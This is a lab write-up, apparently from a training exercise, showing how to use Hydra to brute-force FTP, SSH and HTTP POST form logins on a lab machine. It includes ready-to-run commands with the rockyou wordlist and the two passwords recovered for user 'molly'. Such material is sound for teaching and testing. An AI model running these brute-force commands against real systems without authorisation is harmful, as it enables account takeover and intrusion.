# Using Hydra

## Objective

Use Hydra to brute-force login credentials. Test an FTP login, an SSH login, and a web form login (POST method) on the deployed machine at `10.48.153.241`.

## Tools Used

- Hydra v9.5
- Wordlist: `/usr/share/wordlists/rockyou.txt`

## What I Did

Hydra supports brute-forcing many protocols. According to its official repository, these include Asterisk, AFP, Cisco AAA, FTP, HTTP-FORM-GET, HTTP-FORM-POST, HTTPS-FORM-GET, HTTPS-FORM-POST, ICQ, IMAP, IRC, LDAP, MySQL, Oracle SID, PC-Anywhere, POP3, PostgreSQL, RDP, SMB, SMTP, SNMP, SSH, Telnet, VMware-Auth, VNC, and XMPP.

![Protocols supported by Hydra](../../assets/Pasted%20image%2020260819232839.png)

*Figure: List of protocols Hydra can brute-force, including FTP, HTTP forms, MySQL, RDP, SMB, and SSH.*

1. For FTP, the basic form is:

```bash
hydra -l user -P passlist.txt ftp://10.48.153.241
```

2. For SSH, the form is:

```bash
hydra -l <username> -P <full path to pass> 10.48.153.241 -t 4 ssh
```

| Option | Description |
| --- | --- |
| `-l` | Specifies the (SSH) username for login. |
| `-P` | Indicates a list of passwords. |
| `-t` | Sets the number of threads to spawn. |

3. For a POST web form, the form is:

```bash
sudo hydra <username> <wordlist> 10.48.153.241 http-post-form "<path>:<login_credentials>:<invalid_response>"
```

| Option | Description |
| --- | --- |
| `-l` | The username for (web form) login. |
| `-P` | The password list to use. |
| `http-post-form` | The type of the form is POST. |
| `<path>` | The login page URL, for example `login.php`. |
| `<login_credentials>` | The username and password used to log in, for example `username=^USER^&password=^PASS^`. |
| `<invalid_response>` | Part of the response when the login fails. |
| `-V` | Verbose output for every attempt. |

A more concrete example command to brute-force a POST login form is:

```bash
hydra -l <username> -P <wordlist> 10.48.153.241 http-post-form "/:username=^USER^&password=^PASS^:<invalid_response>" -V
```

If the website does not use the default port, specify the port number using `-s <port>`.

4. I attacked the web login form for user `molly` with the rockyou wordlist:

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.48.153.241 http-post-form "/login:username=^USER^&password=^PASS^:Your username or password is incorrect." -v
```

Hydra reported 14344398 login tries. The page redirected to `https://10.48.153.241:80/login`.

![Hydra web form attack starting](../../assets/Pasted%20image%2020260819234432.png)

*Figure: Hydra http-post-form attack for user molly, showing redirect messages to the login page.*

5. Hydra found the web form password. The login was `molly` and the password was `sunshine`.

![Web form password found](../../assets/Pasted%20image%2020260819234450.png)

*Figure: Hydra result showing host 10.48.153.241, login molly, password sunshine.*

6. I attacked SSH for user `molly` with the same wordlist:

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.48.153.241 ssh
```

Hydra warned that many SSH configurations limit the number of parallel tasks. It recommended reducing the tasks with `-t 4`. It found one valid password: `butterfly`.

![SSH password found](../../assets/Pasted%20image%2020260819235226.png)

*Figure: Hydra SSH result showing host 10.48.153.241, login molly, password butterfly, with 1 valid password found.*

## Findings

- The web form login for `molly` used the password `sunshine`.
- The SSH login for `molly` used the password `butterfly`.
- Both passwords were in the rockyou wordlist.

## What I Learned

- Hydra needs a username, a password list, a target, and a protocol or form type.
- For web forms, Hydra also needs the path, the login fields with `^USER^` and `^PASS^`, and the failure message.
- SSH attacks should use fewer threads, such as `-t 4`, because many SSH servers limit parallel tasks.
- Weak passwords that appear in common wordlists can be found quickly.

## Conclusion

Hydra brute-forced both the web form and SSH logins for the same user. The two services used different weak passwords, and both were found in the rockyou wordlist.
